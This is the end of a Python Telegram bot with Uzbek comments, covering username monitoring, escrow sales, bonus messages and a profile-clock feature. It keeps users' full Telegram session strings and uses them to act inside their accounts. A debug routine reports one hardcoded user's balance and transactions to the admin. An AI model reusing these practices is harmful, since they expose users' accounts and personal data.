                await db.execute(
                    "UPDATE users SET balance = balance + ? WHERE telegram_id = ?",
                    (refund_amount, tid)
                )
            for task_id in task_ids_to_delete:
                await db.execute("DELETE FROM monitoring_tasks WHERE id = ?", (task_id,))
            await db.commit()

        logger.info(
            f"🧹 Fragment cleanup yakunlandi: {len(task_ids_to_delete)} ta nishon o'chirildi, "
            f"{len(user_refunds)} ta foydalanuvchiga pul qaytarildi"
        )

        # Har bir foydalanuvchiga bildirishnoma
        for tid, refund_amount in user_refunds.items():
            unames = user_usernames[tid]
            count = len(unames)
            uname_str = ", ".join(unames[:10])
            if count > 10:
                uname_str += f" va yana {count - 10} ta"

            msg = (
                f"⚠️ <b>Fragment nishonlari o'chirildi!</b>\n\n"
                f"Quyidagi username(lar) <b>Fragment.com auksionida yoki NFT formatida</b> ekanligi "
                f"aniqlanib, nishon ro'yxatidan chiqarildi:\n"
                f"<code>{uname_str}</code>\n\n"
                f"Telegram qoidalariga ko'ra Fragment'dagi nomlarni oddiy usulda "
                f"band qilib bo'lmaydi.\n\n"
                f"💰 Balansingizga <b>+{refund_amount:,} so'm</b> to'liq qaytarildi! ✅"
            )
            try:
                await bot_inst.send_message(tid, msg, parse_mode="HTML")
            except Exception as ne:
                logger.warning(f"Fragment cleanup notify xato ({tid}): {ne}")

    except Exception as e:
        logger.error(f"cleanup_fragment_monitoring_tasks xato: {e}")


async def restore_deleted_monitoring_tasks(bot_inst: Bot):
    """
    Forensik SQLite tahlili orqali noto'g'ri o'chirilgan monitoring nishonlarini tiklaydi.
    Bu tizim xatosi tufayli 'Fragment NFT' deb noto'g'ri o'chirib yuborilgan nishonlarni qaytaradi.
    """
    try:
        # Faqat 1 marta bajarilishini ta'minlash uchun sozlamani tekshiramiz
        already_run = await get_setting("targets_restored", "false")
        if already_run == "true":
            logger.info("✅ Noto'g'ri o'chirilgan nishonlarni tiklash allaqachon bajarilgan, o'tkazib yuboriladi.")
            return

        logger.info("🔍 Forensik tiklash: Noto'g'ri o'chirilgan nishonlarni qidirish boshlandi...")

        # 1. Barcha telegram_id larni bazadan olamiz
        valid_ids = []
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            db.row_factory = aiosqlite.Row
            async with db.execute("SELECT telegram_id FROM users") as cur:
                rows = await cur.fetchall()
                valid_ids = [r['telegram_id'] for r in rows if r['telegram_id']]

            # Hozirda faol monitoringdagi nishonlarni olamiz (qayta tiklamaslik uchun)
            async with db.execute("SELECT telegram_id, username FROM monitoring_tasks WHERE status='monitoring'") as cur:
                active_rows = await cur.fetchall()
                active_pairs = {(r['telegram_id'], r['username'].lower()) for r in active_rows}

        if not valid_ids:
            logger.info("Forensik tiklash: foydalanuvchilar topilmadi, to'xtatildi.")
            await set_setting("targets_restored", "true")
            return

        # 2. SQLite faylini raw formatda o'qiymiz
        import os
        if not os.path.exists(DB_PATH):
            logger.warning(f"Forensik tiklash: {DB_PATH} fayli topilmadi.")
            return

        with open(DB_PATH, 'rb') as f:
            data = f.read()

        import struct
        import re
        import aiohttp

        keyword = b'monitoring'
        idx = 0
        restored_count = 0
        to_restore = [] # list of (telegram_id, username)

        while True:
            idx = data.find(keyword, idx)
            if idx == -1:
                break
            
            # Preceding 50 bytes
            start = max(0, idx - 50)
            chunk = data[start:idx]
            
            # Find username at the end of the chunk
            match = re.search(b'[a-zA-Z0-9_]{4,32}$', chunk)
            if match:
                username = match.group(0).decode('utf-8').lower()
                uname_start_in_chunk = chunk.index(match.group(0))
                before_uname = chunk[:uname_start_in_chunk]
                
                # Match against valid Telegram IDs
                matched_id = None
                for tid in valid_ids:
                    # 4-byte representation
                    if struct.pack('>I', tid & 0xFFFFFFFF) in before_uname:
                        if tid < 2147483648 and struct.pack('>I', tid) in before_uname:
                            matched_id = tid
                            break
                    # 6-byte representation
                    if struct.pack('>Q', tid)[2:] in before_uname:
                        matched_id = tid
                        break
                    # 8-byte representation
                    if struct.pack('>Q', tid) in before_uname:
                        matched_id = tid
                        break
                
                if matched_id:
                    pair = (matched_id, username)
                    if pair not in active_pairs and pair not in to_restore:
                        to_restore.append(pair)
            
            idx += len(keyword)

        logger.info(f"🔍 Forensik tahlil yakunlandi. {len(to_restore)} ta potentsial tiklanadigan nishon aniqlandi.")

        if to_restore:
            price_per_item = int(await get_setting("monitor_price", 10000))
            restored_list = []

            # 3. Fragment bo'lmaganlarini saralab olamiz
            async with aiohttp.ClientSession() as session:
                for tid, username in to_restore:
                    # Haqiqatdan ham Fragment.com NFT emasligini tekshiramiz
                    is_frag = await check_if_fragment_username(session, username)
                    if not is_frag:
                        restored_list.append((tid, username))
                    await asyncio.sleep(0.3)  # limitga tushmaslik uchun

            if restored_list:
                async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                    for tid, username in restored_list:
                        # 1. Monitoring nishonini qayta qo'shamiz
                        await db.execute(
                            "INSERT INTO monitoring_tasks (telegram_id, username, status, paid_amount) VALUES (?, ?, 'monitoring', ?)",
                            (tid, username, price_per_item)
                        )
                        # 2. Qaytarilgan pulni foydalanuvchi balansidan ayiramiz (revert refund)
                        await db.execute(
                            "UPDATE users SET balance = MAX(0, balance - ?) WHERE telegram_id = ?",
                            (price_per_item, tid)
                        )
                        logger.info(f"✅ Qayta tiklandi: @{username} (user: {tid})")
                        restored_count += 1
                    await db.commit()

                # Foydalanuvchilarni xabardor qilish
                for tid, username in restored_list:
                    try:
                        await bot_inst.send_message(
                            tid,
                            f"🎉 <b>Nishoningiz qayta tiklandi!</b>\n\n"
                            f"Tizim xatoligi sababli o'chirib yuborilgan <b>@{username}</b> nishoningiz qayta tiklandi va monitoring faollashtirildi.\n\n"
                            f"💰 Qaytarilgan to'lov (<b>-{price_per_item:,} so'm</b>) balansingizdan qayta yechib olindi. ✅",
                            parse_mode="HTML"
                        )
                    except Exception as ne:
                        logger.warning(f"Tiklash bildirishnomasi xatosi ({tid}): {ne}")

        # Sozlamani saqlaymiz
        await set_setting("targets_restored", "true")
        logger.info(f"🎉 Noto'g'ri o'chirilgan nishonlarni tiklash yakunlandi. Jami tiklandi: {restored_count} ta.")

    except Exception as e:
        logger.error(f"restore_deleted_monitoring_tasks xato: {e}")


async def bonus_notification_loop():
    """Kunlik bonus bildirishnomalar: har kuni 08:00-20:00 (Toshkent vaqti) orasida 1 marta yuboriladi"""
    logger.info("🎁 Bonus notification loop ishga tushdi")
    while True:
        try:
            # Toshkent vaqtini aniqlash (UTC+5)
            uz_time = time.gmtime(time.time() + 5 * 3600)
            hour = uz_time.tm_hour
            today_str = time.strftime('%Y-%m-%d', uz_time)

            # Faqat 08:00-20:00 orasida ishlaydi
            if 8 <= hour < 20:
                async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                    db.row_factory = aiosqlite.Row
                    async with db.execute(
                        "SELECT telegram_id, session_string, last_bonus_date, last_bonus_notify_date FROM users"
                    ) as cur:
                        users_list = await cur.fetchall()

                bonus_amount = int(await get_setting("daily_bonus_amount", 1000))

                for u in users_list:
                    tid = u['telegram_id']
                    if not tid:
                        continue

                    # Bugun xabar yuborilganmi?
                    if u['last_bonus_notify_date'] == today_str:
                        continue  # Bugun allaqachon xabar yuborilgan

                    has_telegram = bool(u['session_string'])
                    already_claimed = (u['last_bonus_date'] == today_str)

                    try:
                        if has_telegram and not already_claimed:
                            # Telegram ulangan, lekin bonus olinmagan → eslatma
                            await bot.send_message(
                                tid,
                                f"🎁 <b>Kunlik Bonusingiz sizni kutmoqda!</b>\n\n"
                                f"Bugun <b>+{bonus_amount:,} so'm</b> bepul bonus olishingiz mumkin!\n"
                                f"Bonusni olish uchun ilovani oching va \"Kunlik Bonus\" tugmasini bosing.\n\n"
                                f"⏰ Bonus har kuni yangilanadi!",
                                parse_mode="HTML"
                            )
                        elif not has_telegram:
                            # Telegram ulanmagan → ulab olishga undash
                            await bot.send_message(
                                tid,
                                f"💡 <b>Kunlik bonusdan quruq qolmang!</b>\n\n"
                                f"Telegram akkauntingizni botga ulagan foydalanuvchilar <b>har kuni {bonus_amount:,} so'm</b> "
                                f"bepul bonus oladi!\n\n"
                                f"Ulash uchun ilovani oching → <b>Akkaunt</b> bo'limi → "
                                f"<b>Telegram Akkauntni Ulash</b>",
                                parse_mode="HTML"
                            )
                        else:
                            # Bugun allaqachon olingan — xabar yuborish shart emas
                            pass

                        # Xabar yuborildi — sanani yangilaymiz
                        if has_telegram or not has_telegram:
                            async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                                await db.execute(
                                    "UPDATE users SET last_bonus_notify_date=? WHERE telegram_id=?",
                                    (today_str, tid)
                                )
                                await db.commit()

                    except Exception as ne:
                        err = str(ne).lower()
                        if 'blocked' in err or 'deactivated' in err or 'not found' in err:
                            pass  # Bloklagan foydalanuvchi — o'tkazib yuboramiz
                        else:
                            logger.warning(f"Bonus notify xato ({tid}): {ne}")

                    await asyncio.sleep(0.05)  # Telegram rate-limit ga tushinmaslik uchun

            # Keyingi tekshirishgacha 3 soat kutamiz
            await asyncio.sleep(3 * 3600)

        except asyncio.CancelledError:
            break
        except Exception as e:
            logger.error(f"bonus_notification_loop xato: {e}")
            await asyncio.sleep(3600)  # Xato bo'lsa 1 soat kutib qayta urinish


async def garant_auto_transfer_loop(bot):
    """Xaridor usernameni olganligini avtomatik kuzatuvchi va pulni o'tkazuvchi loop"""
    logger.info("♻️ Garant auto-transfer loop ishga tushdi")
    from telethon import TelegramClient
    from telethon.sessions import StringSession
    
    while True:
        try:
            async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                db.row_factory = aiosqlite.Row
                # pending_admin holatidagi buyurtmalarni olamiz
                async with db.execute("SELECT * FROM listing_orders WHERE status = 'pending_admin'") as c:
                    pending_orders = await c.fetchall()
            
            for order in pending_orders:
                order_id = order['id']
                listing_id = order['listing_id']
                buyer_id = order['buyer_id']
                price = order['expected_amount']
                
                # E'lonni va usernameni aniqlaymiz
                async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                    db.row_factory = aiosqlite.Row
                    async with db.execute("SELECT * FROM listings WHERE id=?", (listing_id,)) as lc:
                        listing = await lc.fetchone()
                
                if not listing or listing['status'] == 'sold': continue
                username = listing['username']
                seller_id = listing['seller_id']
                
                # Xaridorning sessiyasini olamiz
                buyer = await get_user(buyer_id)
                if not buyer or not buyer.get('session_string'): continue
                
                # Xaridor sessiyasi orqali tekshiramiz
                is_transferred = False
                buyer_client = TelegramClient(StringSession(buyer['session_string']), API_ID, API_HASH)
                try:
                    await buyer_client.connect()
                    entity = await buyer_client.get_entity(username)
                    if hasattr(entity, 'id'):
                        if type(entity).__name__ == 'User':
                            if entity.id == buyer_id:
                                is_transferred = True
                        elif type(entity).__name__ in ('Channel', 'Chat'):
                            if getattr(entity, 'creator', False):
                                is_transferred = True
                except Exception:
                    # Username hali band emas yoki topilmadi (Value error va b.)
                    pass
                finally:
                    if buyer_client.is_connected():
                        await buyer_client.disconnect()
                
                # Agar o'tgan bo'lsa, bitimni yakunlaymiz
                if is_transferred:
                    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                        # Sotuvchiga pul o'tkazamiz
                        await db.execute("UPDATE users SET balance = balance + ? WHERE telegram_id = ?", (price, seller_id))
                        # Holatlarni yangilaymiz
                        await db.execute("UPDATE listing_orders SET status = 'completed' WHERE id = ?", (order_id,))
                        await db.execute("UPDATE listings SET status = 'sold' WHERE id = ?", (listing_id,))
                        await db.commit()
                    
                    # Kanalga va botga bildirishnoma
                    asyncio.create_task(update_channel_listing_post(listing_id, 'sold'))
                    
                    # Garant guruhini topamiz (xabar yozish uchun)
                    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                        db.row_factory = aiosqlite.Row
                        async with db.execute("SELECT group_chat_id FROM garant_groups WHERE listing_id=? ORDER BY id DESC LIMIT 1", (listing_id,)) as gc:
                            gg_row = await gc.fetchone()
                    
                    if gg_row and gg_row['group_chat_id']:
                        group_id = gg_row['group_chat_id']
                        try:
                            await bot.send_message(
                                group_id, 
                                f"✅ <b>DIQQAT!</b>\n\n@{username} muvaffaqiyatli xaridorga o'tdi (tizim buni avtomatik aniqladi).\n\n💰 <b>{price:,} so'm</b> pul sotuvchining botdagi hisobiga o'tkazildi!\n\nSavdo uchun rahmat! 🤝",
                                parse_mode="HTML"
                            )
                        except Exception:
                            pass
                    
                    # Sotuvchi va xaridorga shaxsiy xabar
                    try:
                        await bot.send_message(seller_id, f"🎉 <b>Tabriklaymiz!</b> @{username} sotildi.\n💰 Hisobingizga <b>{price:,} so'm</b> tushdi.", parse_mode="HTML")
                    except Exception: pass
                    try:
                        await bot.send_message(buyer_id, f"🎉 <b>Tabriklaymiz!</b> @{username} ni muvaffaqiyatli xarid qildingiz.", parse_mode="HTML")
                    except Exception: pass
                    
                    logger.info(f"✅ Avto-Garant: @{username} xaridor ({buyer_id}) ga o'tdi, pul sotuvchiga ({seller_id}) o'tkazildi.")
                    
        except Exception as e:
            logger.error(f"Garant auto transfer loop error: {e}")
        
        await asyncio.sleep(15)  # Har 15 soniyada tekshiradi

async def profile_clock_loop(bot):
    """Har daqiqada foydalanuvchilarning profil ismidagi soatni yangilaydi"""
    logger.info("🕒 Profile Clock loop ishga tushdi")
    import datetime
    from telethon import TelegramClient
    from telethon.sessions import StringSession
    from telethon.tl.functions.account import UpdateProfileRequest
    import re
    
    uzb_tz = datetime.timezone(datetime.timedelta(hours=5))
    # API chaqiruvi qancha vaqt olishini taxminan bilamiz (~3-4 soniya)
    # Shuning uchun daqiqa boshlanishidan shu qadar oldin boshlaymiz
    API_LEAD_SECONDS = 4

    while True:
        try:
            now_uzb = datetime.datetime.now(uzb_tz)

            # Keyingi daqiqaning boshlanish vaqtini aniqlaymiz
            next_minute = (now_uzb + datetime.timedelta(minutes=1)).replace(second=0, microsecond=0)
            next_time_str = next_minute.strftime("%H:%M")

            # API ni aynan shu vaqtda boshlash kerak (4 soniya oldin)
            start_at = next_minute - datetime.timedelta(seconds=API_LEAD_SECONDS)
            wait_sec = (start_at - datetime.datetime.now(uzb_tz)).total_seconds()
            if wait_sec > 0:
                await asyncio.sleep(wait_sec)

            # Foydalanuvchilarni olamiz
            async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                db.row_factory = aiosqlite.Row
                async with db.execute("SELECT telegram_id, session_string, clock_base_name FROM users WHERE clock_enabled = 1") as c:
                    users = await c.fetchall()

            # Har bir foydalanuvchi uchun PARALLEL yangilaymiz (ketma-ket emas!)
            async def _update_one(u):
                if not u['session_string']:
                    return
                base_name = (u['clock_base_name'] or '').strip()
                client = None
                try:
                    client = TelegramClient(StringSession(u['session_string']), API_ID, API_HASH)
                    await client.connect()
                    me = await client.get_me()
                    if me:
                        if not base_name:
                            first_name = me.first_name or ""
                            base_name = re.sub(r'\s*\|\s*(?:[\U0001F550-\U0001F567][\uFE0F]?\s*)?\d{2}:\d{2}', '', first_name).strip()[:50]
                            async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                                await db.execute("UPDATE users SET clock_base_name=? WHERE telegram_id=?", (base_name, u['telegram_id']))
                                await db.commit()
                        last_name = me.last_name or ''
                        new_first_name = f"{base_name} | {next_time_str}"
                        await client(UpdateProfileRequest(first_name=new_first_name, last_name=last_name))
                except Exception as e:
                    logger.warning(f"Clock update error for {u['telegram_id']}: {e}")
                finally:
                    if client and client.is_connected():
                        await client.disconnect()

            # Hammasini bir vaqtda ishga tushiramiz
            await asyncio.gather(*[_update_one(u) for u in users], return_exceptions=True)
                        
        except asyncio.CancelledError:
            break
        except Exception as e:
            logger.error(f"Profile Clock Loop xato: {e}")
            await asyncio.sleep(10)

async def garant_cleanup_loop(bot):
    """Garant guruhlarini avtomatik tozalash: 1 soatdan oshgan guruhlar bazadan va Telegramdan o'chiriladi"""
    logger.info("🤝 Garant cleanup loop ishga tushdi")
    while True:
        try:
            now = time.time()
            limit_time = now - 3600  # 1 soat (3600 soniya)
            
            async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                db.row_factory = aiosqlite.Row
                async with db.execute("SELECT * FROM garant_groups WHERE created_at < ?", (limit_time,)) as c:
                    expired_groups = await c.fetchall()
                    
            for g in expired_groups:
                chat_id = g['group_chat_id']
                listing_id = g['listing_id']
                buyer_id = g['buyer_id']
                price = g['price']
                username = g['username']
                
                logger.info(f"Clearing expired Garant group {chat_id} for @{username}")
                
                # 1. Guruhga muddati tugaganligi haqida xabar yuborish
                try:
                    await bot.send_message(
                        chat_id,
                        f"⏰ <b>Ushbu guruhning faoliyat muddati (1 soat) tugadi.</b>\n\n"
                        f"Bitim yakunlanmagan bo'lsa, xaridorning puli avtomatik qaytariladi. "
                        f"Guruh butunlay o'chirilmoqda...",
                        parse_mode="HTML"
                    )
                    await asyncio.sleep(2)  # Xabar yetkazilishi uchun 2 soniya kutamiz
                except Exception: pass
                
                # 2. Guruhni o'chirib tashlaymiz
                try:
                    await delete_telegram_group(chat_id)
                except Exception as de:
                    logger.warning(f"Failed to delete group {chat_id} during cleanup: {de}")
                    
                # 3. Agar bitim yakunlanmagan bo'lsa (pending_admin) — xaridorga refund
                try:
                    async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                        db.row_factory = aiosqlite.Row
                        async with db.execute(
                            "SELECT id FROM listing_orders WHERE listing_id=? AND buyer_id=? AND status='pending_admin'",
                            (listing_id, buyer_id)
                        ) as c:
                            order = await c.fetchone()
                        
                        if order:
                            await db.execute("UPDATE users SET balance = balance + ? WHERE telegram_id = ?", (price, buyer_id))
                            await db.execute("UPDATE listings SET status='active' WHERE id=?", (listing_id,))
                            await db.execute(
                                "UPDATE listing_orders SET status='failed' WHERE listing_id=? AND buyer_id=? AND status='pending_admin'",
                                (listing_id, buyer_id)
                            )
                            await db.commit()
                            logger.info(f"Garant expired: Refunded {price:,} so'm to buyer {buyer_id}")
                            try:
                                await bot.send_message(
                                    buyer_id,
                                    f"⚠️ <b>@{username}</b> bo'yicha garant bitimi 1 soat ichida yakunlanmadi.\n"
                                    f"💰 Pulingiz to'liq balansingizga qaytarildi. ✅\n"
                                    f"🛒 E'lon qaytadan sotuvga chiqarildi.",
                                    parse_mode="HTML"
                                )
                            except: pass
                except Exception as ref_err:
                    logger.error(f"Garant group expiration refund error: {ref_err}")
                
                # 4. Bazadan o'chirish
                async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
                    await db.execute("DELETE FROM garant_groups WHERE group_chat_id = ?", (chat_id,))
                    await db.commit()
                    
        except asyncio.CancelledError:
            break
        except Exception as e:
            logger.error(f"garant_cleanup_loop xato: {e}")
            
        # Har 60 soniyada tekshirib turamiz
        await asyncio.sleep(60)


async def debug_find_databases(bot):
    import os
    import sqlite3
    import datetime
    
    # Keshlanib qolishini oldini olish uchun biroz kutamiz
    await asyncio.sleep(5)
    
    if not ADMIN_IDS:
        logger.warning("Qidirish uchun ADMIN_IDS topilmadi")
        return
    
    admin_id = ADMIN_IDS[0]
    report = "🔍 **Baza fayllarini qidirish hisoboti:**\n\n"
    
    # Qidiriladigan papkalar
    search_dirs = [".", "/app", "/app/data", "/app/database"]
    found_files = []
    
    for d in search_dirs:
        if not os.path.exists(d):
            continue
        try:
            for f in os.listdir(d):
                if f.endswith('.db') or f.endswith('.sqlite') or 'usernamechi' in f:
                    path = os.path.join(d, f)
                    if os.path.isfile(path) and path not in [x['path'] for x in found_files]:
                        try:
                            size = os.path.getsize(path)
                            mtime = os.path.getmtime(path)
                            date_str = datetime.datetime.fromtimestamp(mtime).strftime('%Y-%m-%d %H:%M:%S')
                            
                            # Jadval va ma'lumotlarni tekshirish
                            tables_info = []
                            conn = sqlite3.connect(path)
                            cur = conn.cursor()
                            cur.execute("SELECT name FROM sqlite_master WHERE type='table'")
                            tables = [r[0] for r in cur.fetchall()]
                            for t in ['users', 'payment_cards', 'mandatory_channels', 'settings']:
                                if t in tables:
                                    cur.execute(f"SELECT COUNT(*) FROM {t}")
                                    count = cur.fetchone()[0]
                                    tables_info.append(f"{t}({count})")
                            conn.close()
                                
                            found_files.append({
                                'path': path,
                                'size': size,
                                'date': date_str,
                                'tables': ", ".join(tables_info) if tables_info else "Bo'sh/Jadvalsiz"
                            })
                        except Exception as inner_e:
                            logger.error(f"Error reading file info {path}: {inner_e}")
        except Exception as dir_e:
            logger.error(f"Error listing dir {d}: {dir_e}")
                    
    if not found_files:
        report += "❌ Hech qanday .db yoki .sqlite fayl topilmadi!"
    else:
        for idx, ff in enumerate(found_files):
            report += f"{idx+1}. `{ff['path']}`\n"
            report += f"   Hajmi: {ff['size']:,} bayt\n"
            report += f"   Sana: {ff['date']}\n"
            report += f"   Tarkibi: {ff['tables']}\n\n"
            
    try:
        await bot.send_message(admin_id, report, parse_mode="HTML" if "<" in report else None)
    except Exception as e:
        logger.error(f"Send debug report error: {e}")


async def debug_user_balance(bot):
    import os
    import sqlite3
    
    await asyncio.sleep(6)  # Bot fully started
    
    if not ADMIN_IDS:
        return
    admin_id = ADMIN_IDS[0]
    target_id = 8936835411  # Zuhiriddin
    
    if not os.path.exists(DB_PATH):
        return
        
    try:
        conn = sqlite3.connect(DB_PATH)
        cur = conn.cursor()
        cur.row_factory = sqlite3.Row
        
        # 1. User info
        cur.execute("SELECT * FROM users WHERE telegram_id=?", (target_id,))
        user = cur.fetchone()
        
        if not user:
            await bot.send_message(admin_id, f"❌ ID: {target_id} foydalanuvchisi bazadan topilmadi!")
            conn.close()
            return
            
        user_dict = dict(user)
        report = f"🔍 **Foydalanuvchi Auditi (ID: {target_id}):**\n\n"
        report += f"Ism: {user_dict.get('first_name')}\n"
        report += f"Username: @{user_dict.get('username')}\n"
        report += f"Balans: {user_dict.get('balance'):,} soʻm\n"
        report += f"Savdo balansi: {user_dict.get('seller_balance'):,} soʻm\n"
        report += f"Taklif qilgan referrer: {user_dict.get('referrer_id')}\n"
        report += f"Referral mukofot berilganmi: {user_dict.get('reward_given')}\n\n"
        
        # 2. Karta to'lovlari (payments)
        cur.execute("SELECT * FROM payments WHERE telegram_id=?", (target_id,))
        payments = cur.fetchall()
        report += f"💳 **Karta toʻlovlari ({len(payments)} ta):**\n"
        for p in payments:
            pd = dict(p)
            report += f"- ID: {pd['id']}, Summa: {pd['amount']:,} soʻm, Status: {pd['status']}\n"
        report += "\n"
        
        # 3. Referallari (referrals)
        cur.execute("SELECT * FROM referrals WHERE referrer_id=?", (target_id,))
        refs = cur.fetchall()
        report += f"🎁 **Taklif qilgan referallari ({len(refs)} ta):**\n"
        for r in refs:
            rd = dict(r)
            report += f"- User ID: {rd['user_id']}, Mukofot: {rd['reward_amount']:,} soʻm, Berilganmi: {rd['reward_given']}\n"
        report += "\n"
        
        # 4. Sotgan/Sotib olgan usernamelari (listings & listing_orders)
        cur.execute("SELECT * FROM listings WHERE seller_id=?", (target_id,))
        listings = cur.fetchall()
        report += f"🛍 **Sotuvga qoʻygan eʼlonlari ({len(listings)} ta):**\n"
        for l in listings:
            ld = dict(l)
            report += f"- @{ld['username']}, Narxi: {ld['price']:,} soʻm, Status: {ld['status']}\n"
        report += "\n"
        
        cur.execute("""
            SELECT lo.*, l.seller_id, l.username, l.price 
            FROM listing_orders lo 
            JOIN listings l ON lo.listing_id = l.id 
            WHERE lo.buyer_id=? OR l.seller_id=?
        """, (target_id, target_id))
        orders = cur.fetchall()
        report += f"🛒 **Savdo bitimlari ({len(orders)} ta):**\n"
        for o in orders:
            od = dict(o)
            role = "Xaridor" if od['buyer_id'] == target_id else "Sotuvchi"
            report += f"- @{od['username']}, Narxi: {od['price']:,} soʻm, Rol: {role}, Status: {od['status']}\n"
            
        conn.close()
        await bot.send_message(admin_id, report)
    except Exception as e:
        logger.error(f"Audit error: {e}")
        try:
            await bot.send_message(admin_id, f"Audit xatosi: {e}")
        except: pass


async def main():
    import signal

    global bot

    # DB Schema yaratish (SQLite Volume)
    await init_db()

    bot = Bot(token=BOT_TOKEN)
    # asyncio.create_task(debug_user_balance(bot))
    dp  = Dispatcher()


    dp.include_router(router)

    # Anti-Spam va Auto SaveUser middlewarelarini ro'yxatdan o'tkazamiz
    antispam = AntiSpamMiddleware()
    save_user = SaveUserInfoMiddleware()
    dp.message.outer_middleware(antispam)
    dp.callback_query.outer_middleware(antispam)
    dp.message.outer_middleware(save_user)
    dp.callback_query.outer_middleware(save_user)
    logger.info("🤖 Bot + 🌐 Web ishga tushdi!")

    # 5-dan kam harfli nishonlarni tozalab pulini qaytarish
    asyncio.create_task(cleanup_short_monitoring_tasks(bot))

    # Fragment.com auksionida turgan nishonlarni tozalab pulini qaytarish
    asyncio.create_task(cleanup_fragment_monitoring_tasks(bot))

    # Tizim xatoligi tufayli noto'g'ri o'chirilgan nishonlarni qayta tiklash
    asyncio.create_task(restore_deleted_monitoring_tasks(bot))

    # Orqa fonda monitoring loop ni ishga tushiramiz
    monitoring_task = asyncio.create_task(monitoring_loop(bot))
    
    # Orqa fonda deferred claim loop ni ishga tushiramiz
    deferred_task = asyncio.create_task(deferred_claim_loop(bot))
    
    # Orqa fonda DB Avto-tozalash loop ini ishga tushiramiz
    cleanup_task = asyncio.create_task(auto_cleanup_db_loop())

    # Qoldirib ketilgan bo'sh kanallarni tozalash (har 30 daqiqada)
    orphan_task = asyncio.create_task(cleanup_orphan_channels())

    # Orqa fonda Stealth mijozlarni ishga tushiramiz
    await start_stealth_clients()

    # auth_clients xotirasini 5 daqiqada tozalab turuvchi loop
    asyncio.create_task(_auth_clients_cleanup_loop())

    # Bot ishga tushganda raqami yo'q foydalanuvchilarning raqamlarini avtomatik to'ldiramiz
    asyncio.create_task(auto_refresh_phones())

    # Seanslar yaroqliligini tekshiruvchi fondagi loop
    session_check_task = asyncio.create_task(session_checker_loop())

    # Muddati tugagan auksionlarni avtomatik yopuvchi loop
    auction_task = asyncio.create_task(auction_close_loop(bot))

    # Kunlik bonus bildirsinoma loopini ishga tushiramiz
    bonus_notify_task = asyncio.create_task(bonus_notification_loop())

    # Garant guruhlarini avtomatik tozalash (24 soatdan oshganlarni o'chiradi)
    garant_cleanup_task = asyncio.create_task(garant_cleanup_loop(bot))

    # Avtomatik Garant (transfer tekshiruvi)
    garant_auto_task = asyncio.create_task(garant_auto_transfer_loop(bot))
    
    # Profilga soat o'rnatish
    profile_clock_task = asyncio.create_task(profile_clock_loop(bot))

    # Admin uchun premium username hunter
    premium_hunter_task = asyncio.create_task(admin_premium_hunter_loop(bot))

    # Aiogram bot va FastAPI parallel ishlatish
    config = uvicorn.Config(app, host="0.0.0.0", port=int(os.getenv("PORT", 8000)), log_level="warning")
    server = uvicorn.Server(config)

    # Graceful shutdown: SIGTERM va SIGINT uchun
    loop = asyncio.get_event_loop()
    bg_tasks: list[asyncio.Task] = [monitoring_task, deferred_task, session_check_task, cleanup_task, orphan_task, auction_task, bonus_notify_task, garant_cleanup_task, garant_auto_task, profile_clock_task, premium_hunter_task]

    async def _shutdown():
        logger.info("⏹ Graceful shutdown boshlandi...")
        for t in bg_tasks:
            t.cancel()
        await asyncio.gather(*bg_tasks, return_exceptions=True)
        await bot.session.close()
        logger.info("✅ Toza to'xtatildi.")

    for sig in (signal.SIGTERM, signal.SIGINT):
        try:
            loop.add_signal_handler(sig, lambda: asyncio.create_task(_shutdown()))
        except NotImplementedError:
            pass  # Windows da signal_handler ishlamaydi, lekin Railway Linux da ishlaydi

    # Telegram webhook'ni tozalash (agar boshqa joydan webhook qo'yilgan bo'lsa polling to'xtab qolishining oldini oladi)
    try:
        await bot.delete_webhook(drop_pending_updates=False)
        logger.info("✅ Telegram webhook tozalandi, Polling faollashdi.")
    except Exception as e:
        logger.warning(f"delete_webhook ogohlantirish: {e}")

    await asyncio.gather(
        dp.start_polling(bot, allowed_updates=dp.resolve_used_update_types()),
        server.serve()
    )

if __name__ == "__main__":
    asyncio.run(main())
